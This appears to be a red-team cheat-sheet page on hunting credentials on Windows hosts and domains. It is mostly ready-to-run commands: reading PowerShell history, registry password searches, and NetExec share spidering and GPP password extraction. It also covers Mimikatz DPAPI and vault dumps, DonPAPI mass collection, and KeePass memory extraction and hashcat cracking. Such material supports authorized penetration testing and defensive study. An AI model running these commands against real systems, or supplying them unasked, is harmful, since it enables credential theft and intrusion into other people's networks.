# Credential Hunting & Vaults

Search filesystems, PowerShell history, registry hives, password managers, and Windows Credential Manager for plaintext secrets before touching LSASS.

---

## 1. High-Value File Locations

- `C:\Unattend.xml`
- `C:\Windows\Panther\Unattend.xml`
- `C:\Windows\Panther\Unattend\Unattend.xml`
- `C:\sysprep.inf`
- `web.config` in IIS roots (`C:\inetpub\wwwroot\`)
- SYSVOL Group Policy Preferences (`Groups.xml`, `Services.xml`, `ScheduledTasks.xml` — legacy `cpassword`, decrypt with `gpp-decrypt`)

---

## 2. PowerShell `PSReadLine` History & Registry

{% tabs %}
{% tab title="Windows" %}
```cmd
# Every command typed in interactive PowerShell
type C:\Users\<USER>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# Registry password search
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s
```
{% endtab %}
{% tab title="Linux (NetExec)" %}
```bash
# Spider shares for sensitive files
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> \
  --spider "C$" --pattern "unattend*,*.kdbx,*.config,ConsoleHost_history.txt,*pass*"

# Check SYSVOL for legacy GPP cpassword
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M gpp_password
```
{% endtab %}
{% endtabs %}

---

## 3. Windows Credential Manager & DPAPI Vaults

{% tabs %}
{% tab title="Windows" %}
```cmd
vaultcmd /list
vaultcmd /listproperties:"Web Credentials"
cmdkey /list
```
```powershell
. C:\AD\Tools\Get-WebCredentials.ps1
Get-WebCredentials
```
```text
# Mimikatz DPAPI / Credential Manager dump
mimikatz # dpapi::cred /in:C:\Users\<USER>\AppData\Local\Microsoft\Credentials\<GUID>
mimikatz # vault::cred /patch
```
{% endtab %}
{% tab title="Linux (DonPAPI / NetExec)" %}
```bash
# Automated DPAPI secret extraction across targets
donpapi collect -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> <TARGET_IP_OR_RANGE>
```
{% endtab %}
{% endtabs %}

---

## 4. KeePass (`.kdbx`) Hunting

1. Locate database files: `dir /s /b C:\*.kdbx`
2. If KeePass is unlocked in another user's session, dump process memory (`KeePass` CVE-2023-32784 master password extractor) or capture keystrokes.
3. Crack `.kdbx` offline if needed: `keepass2john Database.kdbx > kp.hash && hashcat -m 13400 kp.hash wordlist.txt`.

